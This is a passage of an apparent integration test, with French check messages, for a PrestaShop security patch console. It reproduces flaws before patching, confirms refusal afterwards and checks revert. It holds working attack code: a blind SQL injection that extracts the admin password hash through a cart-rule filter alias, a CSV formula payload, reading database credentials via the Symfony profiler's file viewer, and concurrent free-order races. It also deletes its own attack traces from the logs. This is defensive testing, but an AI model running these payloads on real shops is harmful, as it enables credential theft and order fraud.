    php(`Configuration::updateValue('PS_SHOP_ENABLE', ${Number(was.enable) ? 1 : 0}); Configuration::updateValue('PS_MAINTENANCE_IP', base64_decode('${b64(String(was.ips || ''))}')); echo 'ok';`);
    out.A2 = spoofed === 200 ? 'maintenance contournée' : `refus (${spoofed})`;
    // A5: the export of the customers, the last name « =1+2 ».
    const page = await login();
    await page.goto(await linkTo(page, 'sell/customers/?'));
    const exportUrl = await linkTo(page, 'customers/export');
    const csv = exportUrl ? await (await page.context().request.get(exportUrl)).text() : '';
    out.A5 = /;'=1\+2;/.test(csv) ? 'refus' : (/;=1\+2;/.test(csv) ? 'formule brute' : 'introuvable');
    out.exportHeader = csv.split('\n')[0].slice(0, 40);
    // A3: the legacy list of the cart rules filtered with an alias carrying a subquery, true then false.
    const rows = async (alias) => {
      const session = await login();
      const url = await linkTo(session, 'controller=AdminCartRules');
      const form = { submitFiltercart_rule: '1' };
      form[`cart_ruleFilter_${alias}!code`] = 'zzzz';
      const html = await (await session.context().request.post(url, { form })).text();
      const table = (html.match(/<table[^>]*id="table-cart_rule"[\s\S]*?<\/table>/) || [''])[0];
      await session.context().close();
      return { rows: new Set(table.match(/id_cart_rule=\d+/g) || []).size, sqlError: /Unknown column|SQL syntax|PrestaShopDatabaseException/.test(html) };
    };
    const q = (c) => `(SELECT/**/COUNT(*)/**/FROM/**/${'ps_'}employee/**/WHERE/**/id_employee=1/**/AND/**/ASCII(SUBSTRING(passwd,1,1))=${c})=1/**/OR/**/a`;
    const yes = await rows(q(36));
    const no = await rows(q(37));
    // Fixed, the alias is a column name: an SQL error (Unknown column), as on 9.1.5 itself, and no more oracle.
    out.A3 = yes.rows !== no.rows ? 'sous-requête exécutée' : 'refus';
    out.A3sql = yes.sqlError || no.sqlError;
    // Normal use of the same list: filtered on a code.
    const url = await linkTo(page, 'controller=AdminCartRules');
    const html = await (await page.context().request.post(url, { form: { submitFiltercart_rule: '1', cart_ruleFilter_code: 'CIA3ONE' } })).text();
    out.filter = new Set(((html.match(/<table[^>]*id="table-cart_rule"[\s\S]*?<\/table>/) || [''])[0]).match(/id_cart_rule=\d+/g) || []).size;
    await page.context().request.post(url, { form: { submitResetcart_rule: '1' } });
    // A4: the notifications asked by an employee with the profile Translator; the administrator's.
    // The translator lands on Translations, a page of its profile (the dashboard would refuse it).
    const translator = await login(data.translator, PASSWD);
    const token = new URL(translator.url()).searchParams.get('_token')
      || await translator.evaluate(() => { const a = [...document.querySelectorAll('a[href*="_token="]')][0]; return a ? new URL(a.href).searchParams.get('_token') : null; });
    const body = await (await translator.context().request.post(`${admin}/index.php/common/notifications?_token=${token}`)).text();
    // Visible: the orders or the customers of the shop, with their names (an answer refused is not this JSON).
    const notified = json(body) || {};
    const names = ['order', 'customer'].flatMap((key) => ((notified[key] || {}).results || []).map((row) => row.customer_name || row.lastname || ''));
    out.A4 = names.some((name) => /Secu/.test(name)) ? 'données clients visibles' : 'refus';
    const adminToken = new URL(page.url()).searchParams.get('_token') || token;
    const notifications = await page.context().request.post(`${admin}/index.php/common/notifications?_token=${adminToken}`);
    out.notifications = notifications.status();
    await translator.context().close();
    await page.context().close();
    return out;
  };

  // D1: the profiler of Symfony in debug mode (the shop of the test runs with PS_DEV_MODE=1). A login to the back office
  // with a wrong password carrying a marker; the profile of that request and its toolbar (_wdt) asked with no cookie,
  // then the profile and the toolbar of a request to the Admin API asked from the Admin API itself; and the file viewer
  // of the profiler (_profiler/open) on both sides, asked for app/config/parameters.php.
  const d1 = async () => {
    const marker = `PRESTAI-D1-${stamp()}`;
    const page = await t.page();
    await page.goto(`${admin}/index.php?controller=AdminLogin`);
    await page.fill('#email', t.env.adminMail);
    await page.fill('#passwd', marker);
    const [posted] = await Promise.all([page.waitForResponse((r) => r.request().method() === 'POST' && /login/i.test(r.url())), page.click('#submit_login')]);
    const adminToken = posted.headers()['x-debug-token'] || '';
    await page.context().close();
    const apiToken = (await fetch(`${base}/admin-api/products`, { redirect: 'manual' })).headers.get('x-debug-token') || '';
    const ask = async (url) => {
      const response = await fetch(url, { redirect: 'manual' });
      const body = await response.text();
      return { status: response.status, login: /\/login\b/.test(response.headers.get('location') || ''), marker: body.includes(marker), body: body.slice(0, 40) };
    };
    // The file holds the credentials of the database and the secrets of the shop: only the presence of one of its key
    // names is kept, nothing of the file goes in the report.
    const read = async (root) => {
      const response = await fetch(`${root}/_profiler/open?file=app/config/parameters.php&line=1`, { redirect: 'manual' });
      const body = await response.text();
      return { status: response.status, login: /\/login\b/.test(response.headers.get('location') || ''), keys: body.includes('database_password') };
    };
    // After the patch the Admin API records no profile: its routes are asked with the token of the back office.
    return { adminToken, apiToken,
      adminProfiler: await ask(`${admin}/_profiler/${adminToken || 'none'}?panel=request`), adminToolbar: await ask(`${admin}/_wdt/${adminToken || 'none'}`),
      apiProfiler: await ask(`${base}/admin-api/_profiler/${apiToken || adminToken || 'none'}`), apiToolbar: await ask(`${base}/admin-api/_wdt/${apiToken || adminToken || 'none'}`),
      adminFile: await read(admin), apiFile: await read(`${base}/admin-api`) };
  };
  const d1Seen = (d) => d.adminToken !== '' && d.adminProfiler.status === 200 && d.adminProfiler.marker === true && d.adminToolbar.status === 200
    && d.apiToken !== '' && d.apiProfiler.status === 200 && d.apiToolbar.status === 200
    && d.adminFile.status === 200 && d.adminFile.keys === true && d.apiFile.status === 200 && d.apiFile.keys === true;

  // B8 / B9: free carts (a voucher of 100 %, free shipping); each free order asked several times at once.
  const freeCarts = (scenario, count, uses) => json(php(`$stamp = '${stamp()}';
Context::getContext()->container = PrestaShop\\PrestaShop\\Adapter\\ContainerBuilder::getContainer('front', _PS_MODE_DEV_);
Configuration::updateValue('PS_CART_FOLLOWING', 1);
Configuration::updateValue('PS_ORDER_OUT_OF_STOCK', 1);
$idLang = (int) Configuration::get('PS_LANG_DEFAULT');
$idProduct = (int) Db::getInstance()->getValue('SELECT id_product FROM ' . _DB_PREFIX_ . 'product WHERE active = 1 ORDER BY id_product');
$idCarrier = (int) Db::getInstance()->getValue('SELECT id_carrier FROM ' . _DB_PREFIX_ . 'carrier WHERE active = 1 AND deleted = 0 ORDER BY id_carrier');
$rule = null;
if (${uses} > 0) {
    $rule = new CartRule();
    foreach (Language::getIDs(false) as $id) { $rule->name[$id] = 'CI ${scenario}'; }
    $rule->code = 'CI' . strtoupper('${scenario}') . $stamp; $rule->reduction_percent = 100; $rule->free_shipping = 1; $rule->quantity = ${uses}; $rule->quantity_per_user = 100;
    $rule->date_from = date('Y-m-d H:i:s', time() - 3600); $rule->date_to = date('Y-m-d H:i:s', time() + 86400); $rule->active = 1; $rule->add();
}
$out = ['rule' => $rule ? (int) $rule->id : 0, 'carts' => []];
$hashing = new PrestaShop\\PrestaShop\\Core\\Crypto\\Hashing();
for ($i = 0; $i < ${count}; ++$i) {
    $c = new Customer(); $c->firstname = 'Secu'; $c->lastname = 'Proof'; $c->email = 'secu-${scenario}-' . $i . '-' . $stamp . '@example.com';
    $c->passwd = $hashing->hash('${PASSWD}'); $c->id_lang = $idLang; $c->active = 1; $c->add();
    $a = new Address(); $a->id_customer = $c->id; $a->alias = 'Home'; $a->firstname = 'Secu'; $a->lastname = 'Proof'; $a->address1 = '1 rue de la Paix';
    $a->postcode = '75002'; $a->city = 'Paris'; $a->id_country = (int) Country::getByIso('FR'); $a->phone = '0102030405'; $a->add();
    $g = new Guest(); $g->id_customer = $c->id; $g->add();
    $cart = new Cart(); $cart->id_guest = (int) $g->id; $cart->id_customer = $c->id; $cart->id_address_delivery = $a->id; $cart->id_address_invoice = $a->id; $cart->id_lang = $idLang;
    $cart->id_currency = (int) Configuration::get('PS_CURRENCY_DEFAULT'); $cart->id_carrier = $idCarrier; $cart->secure_key = $c->secure_key; $cart->id_shop = 1; $cart->add();
    $context = Context::getContext(); $context->cart = $cart; $context->customer = $c; $context->currency = new Currency((int) $cart->id_currency); $context->language = new Language($idLang); $context->shop = new Shop(1);
    $cart->updateQty(1, $idProduct);
    $cart->setDeliveryOption([(int) $a->id => $idCarrier . ',']); $cart->update();
    if ($rule) { $cart->addCartRule((int) $rule->id); }
    $out['carts'][] = ['email' => $c->email, 'cart' => (int) $cart->id, 'total' => (float) $cart->getOrderTotal(true, Cart::BOTH)];
}
echo json_encode($out);`)) || { carts: [] };
  const customerSession = async (email) => {
    const page = await t.page();
    await page.goto(`${base}/index.php?controller=authentication`);
    await page.fill('#login-form [name="email"]', email);
    await page.fill('#login-form [name="password"]', PASSWD);
    await Promise.all([page.waitForLoadState('load'), page.click('#login-form button[type="submit"], #submit-login')]);
    return page;
  };
  const counts = (rule, carts) => json(php(`$orders = [];
foreach ([${carts.join(',')}] as $id) { $orders[$id] = (int) Db::getInstance()->getValue('SELECT COUNT(*) FROM ' . _DB_PREFIX_ . 'orders WHERE id_cart = ' . (int) $id); }
echo json_encode(['orders' => $orders, 'uses' => (int) Db::getInstance()->getValue('SELECT COUNT(*) FROM ' . _DB_PREFIX_ . 'order_cart_rule WHERE id_cart_rule = ${Number(rule) || 0}')]);`)) || {};
  const race = async (setup, times) => {
    const shots = [];
    const pages = [];
    for (const cart of setup.carts) {
      const page = await customerSession(cart.email);
      pages.push(page);
      // Only the cookie of PrestaShop, not PHPSESSID: the lock of the PHP session would make the requests wait.
      const cookie = (await page.context().cookies()).filter((c) => /^PrestaShop-/.test(c.name)).map((c) => `${c.name}=${c.value}`).join('; ');
      for (let i = 0; i < times; i += 1) {
        shots.push(fetch(`${base}/index.php?controller=order-confirmation&free_order=1&id_cart=${cart.cart}`, { redirect: 'manual', headers: { Cookie: cookie } }).catch(() => null));
      }
    }
    await Promise.all(shots);
    for (const page of pages) {
      await page.context().close();
    }
    return counts(setup.rule, setup.carts.map((c) => c.cart));
  };

  // 3. Before the patches: the flaws seen.
  const before = {};
  if (has('customization-file')) {
    before.B17 = await b17();
    t.check('Avant le correctif : B17 reproduite (fichier de personnalisation servi avec la référence seule)', before.B17.refOnly === 'fichier' && before.B17.withKey === 'fichier', brief(before.B17));
  }
  if (has('password-reset-token')) {
    before.B18 = await b18();
    t.check('Avant le correctif : B18 reproduite (jeton = sha1(heure . id - clé secrète), accepté par la page)', before.B18.predictable === true && before.B18.computed === 'formulaire', brief(before.B18));
  }
  if (has('catch-up-9-1-5')) {
    before.A = await catchUp();
    t.check('Avant le rattrapage : A1, A2, A3, A4, A5 reproduites', before.A.A1 !== 'refus' && before.A.A2 === 'maintenance contournée' && before.A.A3 === 'sous-requête exécutée'
      && before.A.A4 === 'données clients visibles' && before.A.A5 === 'formule brute', brief(before.A));
  }
  if (has('svg-upload')) {
    before.B2 = await b2();
    t.check('Avant le correctif : B2 reproduite (SVG avec script déposé par le gestionnaire de fichiers dans img/cms/ et servi ; logo SVG piégé accepté)',
      before.B2.manager !== 'none' && before.B2.managerServed === true && before.B2.logo === 'déposé', brief(before.B2));
  }
  if (has('order-update-right')) {
    before.B10 = await b10();
    t.check('Avant le correctif : B10 reproduite (employé « ajouter » mais pas « modifier » : un produit ajouté à une commande)',
      before.B10.granted.add === true && before.B10.granted.edit === false && before.B10.status !== 403 && before.B10.added === true, brief(before.B10));
  }
  if (has('translations')) {
    before.B12 = await b12();
    t.check('Avant le correctif : B12 reproduite (nom de module en ../ : le fichier hors du dossier des modules inclus)', before.B12.included === 'inclus', brief(before.B12));
    before.B14 = await b14();
    t.check('Avant le correctif : B14 reproduite (nom d’e-mail en ../ : le fichier écrit hors du dossier des e-mails)', before.B14.written === 'écrit', brief(before.B14));
  }
  if (has('debug-tools')) {
    before.D1 = await d1();
    t.check('Avant le correctif : D1 reproduite (mode débogage : profil de la connexion au back-office, mot de passe tapé compris, barre _wdt et app/config/parameters.php lus sans connexion ; profil, barre et fichier servis par l’API d’administration)',
      d1Seen(before.D1), brief(before.D1));
  }
  if (has('debug-cookie')) {
    before.B15 = b15(false);
    t.check('Avant le correctif : B15 reproduite (nom de cookie de débogage avec du PHP : eval() glissé dans l’expression de _PS_MODE_DEV_)', before.B15.injected === true, brief(before.B15));
  }

  // 4. The patches applied by the console, each file checked.
  for (const patch of patches) {
    const result = cli('apply', patch.key, '--confirm=OUI', '--files=/tmp/prestai-patches/files');
    const off = patch.files.filter((f) => shaIn(f.path) !== f.after).map((f) => f.path);
    t.check(`${patch.key} appliqué par la console : ${patch.files.length} fichier(s) aux empreintes du catalogue`, result.code === 0 && new RegExp(`${patch.key}: applied`).test(result.out) && off.length === 0,
      brief({ code: result.code, out: result.out.slice(-300), off }));
  }
  s = state();
  t.check('Après application : chaque correctif « appliqué »', keys.every((k) => (s.patches || {})[k] === 'applied'), brief(s.patches));

  // 5. After: the flaws refused, normal use.
  if (has('concurrent-orders')) {
    const services = json(php(`$out = [];
$container = PrestaShop\\PrestaShop\\Adapter\\ContainerBuilder::getContainer('front', false);
foreach (['PrestaShop\\PrestaShop\\Adapter\\Order\\OrderCreationLock', 'PrestaShop\\PrestaShop\\Adapter\\CartRule\\CartRuleQuantityReserver'] as $id) {
    try { $out[substr($id, strrpos($id, '\\\\') + 1)] = get_class($container->get($id)); } catch (Throwable $e) { $out[substr($id, strrpos($id, '\\\\') + 1)] = 'absent'; }
}
echo json_encode($out);`)) || {};
    t.check('B8/B9 : services du verrou de commande et de la réservation du bon dans le conteneur du front (prod)', services.OrderCreationLock && services.OrderCreationLock !== 'absent'
      && services.CartRuleQuantityReserver && services.CartRuleQuantityReserver !== 'absent', brief(services));
    const b9 = freeCarts('b9', 1, 100);
    const b9Count = await race(b9, 6);
    t.check('B9 refusée : un panier gratuit demandé six fois en même temps donne une seule commande', Object.values(b9Count.orders || {}).join() === '1', brief(b9Count));
    // A refused duplicate on the cart that now holds one order. The lock serializes concurrent checkouts, so once the
    // winner has committed, this core guard (OrderExists) is what rejects a later order on the same cart; it refuses and
    // leaves an audit trace in the logs. Done deliberately here so the trace is always present, where the race leaves it
    // only when a loser threads the window between the controller's early return and the commit.
    const dup = json(php(`Context::getContext()->container = PrestaShop\\PrestaShop\\Adapter\\ContainerBuilder::getContainer('front', _PS_MODE_DEV_);
$cart = new Cart(${b9.carts[0].cart});
$ctx = Context::getContext();
$ctx->cart = $cart; $ctx->customer = new Customer((int) $cart->id_customer); $ctx->currency = new Currency((int) $cart->id_currency);
$ctx->language = new Language((int) $cart->id_lang); $ctx->shop = new Shop((int) $cart->id_shop);
$refused = false; $msg = '';
try { (new PaymentFree())->validateOrder((int) $cart->id, (int) Configuration::get('PS_OS_PAYMENT'), 0, 'Free order', null, [], null, false, $cart->secure_key); }
catch (Throwable $e) { $refused = true; $msg = $e->getMessage(); }
echo json_encode(['refused' => $refused, 'msg' => $msg]);`)) || {};
    t.check('B8/B9 : une seconde commande sur un panier déjà commandé refusée et journalisée (trace d’audit)',
      dup.refused === true && /already been placed/.test(dup.msg || ''), brief(dup));
    const b8 = freeCarts('b8', 2, 1);
    const b8Count = await race(b8, 6);
    const orders = Object.values(b8Count.orders || {});
    t.check('B8 refusée : deux paniers, un bon d’une seule utilisation, six demandes chacun en même temps : le bon utilisé une fois', b8Count.uses === 1 && orders.every((n) => n <= 1),
      brief(b8Count));
    // Normal use: an order paid by bank wire, through the front office.
    const paid = freeCarts('paid', 1, 0);
    const page = await customerSession(paid.carts[0].email);
    const response = await page.context().request.post(`${base}/index.php?fc=module&module=ps_wirepayment&controller=validation`, { maxRedirects: 0, form: {} });
    await page.context().close();
    const paidCount = counts(0, paid.carts.map((c) => c.cart));
    t.check('Usage normal : commande payée par virement depuis le front (une commande)', Object.values(paidCount.orders || {}).join() === '1', brief({ status: response.status(), paidCount }));
    const one = freeCarts('one', 1, 5);
    const oneCount = await race(one, 1);
    t.check('Usage normal : commande gratuite avec un bon de réduction (une commande, le bon utilisé une fois)', Object.values(oneCount.orders || {}).join() === '1' && oneCount.uses === 1, brief(oneCount));
  }
  if (has('customization-file')) {
    const after = await b17();
    t.check('B17 refusée : référence seule ou mauvaise clé refusées, référence et clé de la commande servent le fichier',
      after.refOnly === 'refus' && after.wrongKey === 'refus' && after.withKey === 'fichier', brief(after));
  }
  if (has('password-reset-token')) {
    const after = await b18();
    t.check('B18 refusée : jeton aléatoire (pas sha1(heure . id - clé)), jeton calculé refusé, jeton reçu accepté ; employé : faux jeton refusé, vrai jeton accepté',
      after.predictable === false && after.computed === 'refus' && after.stored === 'formulaire' && after.employeeWrong === 'refus' && after.employeeStored === 'changé', brief(after));
  }
  if (has('catch-up-9-1-5')) {
    const after = await catchUp();
    t.check('A1 à A5 refusées après le rattrapage ; usage normal : liste filtrée (1 ligne), notifications (200), export des clients',
      after.A1 === 'refus' && after.A2 !== 'maintenance contournée' && after.A3 === 'refus' && after.A4 === 'refus' && after.A5 === 'refus'
      && after.filter === 1 && after.notifications === 200 && /;/.test(after.exportHeader), brief(after));
  }
  if (has('svg-upload')) {
    const after = await b2();
    t.check('B2 refusée : le SVG avec script refusé par le gestionnaire de fichiers (rien dans img/cms/) et par le logo (PS_LOGO non piégé)',
      after.manager === 'none' && after.logo === 'refus', brief(after));
  }
  if (has('order-update-right')) {
    const after = await b10();
    t.check('B10 refusée : l’employé « ajouter » mais pas « modifier » reçoit 403, aucun produit ajouté',
      after.granted.add === true && after.granted.edit === false && after.status === 403 && after.added === false, brief(after));
  }
  if (has('translations')) {
    const after12 = await b12();
    t.check('B12 refusée : le nom de module hors de la liste des modules installés ignoré, rien inclus', after12.included === 'refus', brief(after12));
    const after14 = await b14();
    t.check('B14 refusée : le nom d’e-mail en ../ refusé (nom d’e-mail invalide), rien écrit hors du dossier des e-mails', after14.written === 'refus', brief(after14));
  }
  if (has('debug-cookie')) {
    const after = b15(true);
    t.check('B15 refusée : l’expression refuse le nom piégé (exception), le validateur le rejette, l’écriture de _PS_MODE_DEV_ refusée avant tout écrit',
      after.injected === false && after.expr === 'refus' && after.rejected === true && after.writeGuard === 'refus', brief(after));
  }

  if (has('debug-tools')) {
    const after = await d1();
    t.check('D1 refusée : profil, barre _wdt et lecture de fichier du back-office redirigés vers la connexion (mot de passe et app/config/parameters.php illisibles), 403 sur l’API d’administration, qui n’enregistre plus de profil',
      after.adminToken !== '' && after.adminProfiler.status === 302 && after.adminProfiler.login === true && after.adminProfiler.marker === false
      && after.adminToolbar.status === 302 && after.adminToolbar.login === true && after.apiToken === '' && after.apiProfiler.status === 403 && after.apiToolbar.status === 403
      && after.adminFile.status === 302 && after.adminFile.login === true && after.adminFile.keys === false && after.apiFile.status === 403 && after.apiFile.keys === false, brief(after));
    // Normal use: the profiler for a logged-in employee; the Admin API with PS_ADMIN_API_FORCE_DEBUG_SECURED at 0, the
    // setting of a developer, serves it again (as 9.2.2 does).
    const page = await login();
    const own = await page.context().request.get(`${admin}/_profiler/${after.adminToken}?panel=request`, { maxRedirects: 0 });
    const ownBody = await own.text();
    await page.context().close();
    const secured = String(php(`echo (int) Configuration::get('PS_ADMIN_API_FORCE_DEBUG_SECURED');`)).trim();
    php(`Configuration::updateValue('PS_ADMIN_API_FORCE_DEBUG_SECURED', 0); echo 'ok';`);
    const openToken = (await fetch(`${base}/admin-api/products`, { redirect: 'manual' })).headers.get('x-debug-token') || '';
    const open = openToken ? (await fetch(`${base}/admin-api/_profiler/${openToken}`, { redirect: 'manual' })).status : 0;
    php(`Configuration::updateValue('PS_ADMIN_API_FORCE_DEBUG_SECURED', ${Number(secured) ? 1 : 0}); echo 'ok';`);
    t.check('Usage normal en mode débogage : profileur ouvert à l’employé connecté ; API d’administration avec PS_ADMIN_API_FORCE_DEBUG_SECURED à 0 (réglage de développement) : profileur servi, comme 9.2.2',
      own.status() === 200 && ownBody.includes(after.adminToken) && secured === '1' && openToken !== '' && open === 200, brief({ own: own.status(), secured, openToken, open }));
  }

  // 6. Reverted by the console: the official files back.
  for (const patch of patches.slice().reverse()) {
    const result = cli('revert', patch.key, '--confirm=OUI');
    const off = patch.files.filter((f) => shaIn(f.path) !== (f.before === 'absent' ? 'absent' : f.before)).map((f) => f.path);
    t.check(`${patch.key} retiré par la console : fichiers officiels remis, fichiers nouveaux supprimés`, result.code === 0 && off.length === 0, brief({ code: result.code, out: result.out.slice(-200), off }));
  }
  s = state();
  t.check('Après le retour arrière : chaque correctif de nouveau « à appliquer »', keys.every((k) => (s.patches || {})[k] === 'to_apply'), brief(s.patches));
  if (has('customization-file')) {
    const again = await b17();
    t.check('Après le retour arrière : B17 de nouveau reproduite (le retour arrière remet bien le code d’origine)', again.refOnly === 'fichier', brief(again));
  }
  if (has('debug-tools')) {
    const again = await d1();
    t.check('Après le retour arrière : D1 de nouveau reproduite (fichiers d’origine et cache vidé : profileur et app/config/parameters.php lus sans connexion)', d1Seen(again), brief(again));
  }

  // 7. The traces of the attacks refused, expected in the logs: counted, then removed, and only them (the lines and
  // rows written since the start of the test that carry these messages).
  const noise = {
    cart: 'Cart cannot be loaded or an order has already been placed using this cart',
    column: "Unknown column '(SELECT/**/COUNT(*)/**/FROM/**/",
    denied: 'You do not have permission to view this.',
    // D1: the requests of the test to the Admin API carry no token (401).
    token: 'TokenAuthenticator: No Authorization header provided',
  };
  const removed = json(php(`$marks = json_decode(base64_decode('${b64(marks)}'), true);
$noise = json_decode(base64_decode('${b64(JSON.stringify(noise))}'), true);
$removed = array_fill_keys(array_keys($noise), 0);
foreach (glob(_PS_ROOT_DIR_ . '/var/logs/*.log') ?: [] as $file) {
    $from = isset($marks['files'][basename($file)]) ? (int) $marks['files'][basename($file)] : 0;
    $all = (string) file_get_contents($file);
    $kept = [];
    foreach (explode("\n", substr($all, $from)) as $line) {
        $hit = null;
        foreach ($noise as $key => $text) { if (strpos($line, $text) !== false) { $hit = $key; } }
        if ($hit === null) { $kept[] = $line; } else { ++$removed[$hit]; }
    }
    file_put_contents($file, substr($all, 0, $from) . implode("\n", $kept));
}
$db = Db::getInstance();
foreach ($noise as $key => $text) {
    $where = 'id_log > ' . (int) $marks['log'] . " AND message LIKE '" . pSQL($text) . "%'";
    $removed[$key] += (int) $db->getValue('SELECT COUNT(*) FROM ' . _DB_PREFIX_ . 'log WHERE ' . $where);
    $db->delete('log', $where);
}
echo json_encode($removed);`)) || {};
  const traces = [has('concurrent-orders') ? 'paniers en double refusés par le verrou' : '', has('catch-up-9-1-5') ? 'colonne inconnue de A3, 403 de A4' : '',
    has('debug-tools') ? 'requêtes de D1 sans jeton à l’API d’administration' : ''].filter(Boolean);
  t.check(`Journaux : traces attendues des attaques refusées, comptées puis retirées (${traces.join(', ')})`,
    (!has('concurrent-orders') || removed.cart > 0) && (!has('catch-up-9-1-5') || (removed.column > 0 && removed.denied > 0)) && (!has('debug-tools') || removed.token > 0), brief(removed));
});

// -1, 0, 1 as version_compare.
function cmp(a, b) {
  const x = String(a).split('.').map(Number);
  const y = String(b).split('.').map(Number);
  for (let i = 0; i < Math.max(x.length, y.length); i += 1) {
    const d = (x[i] || 0) - (y[i] || 0);
    if (d) {
      return d < 0 ? -1 : 1;
    }
  }
  return 0;
}
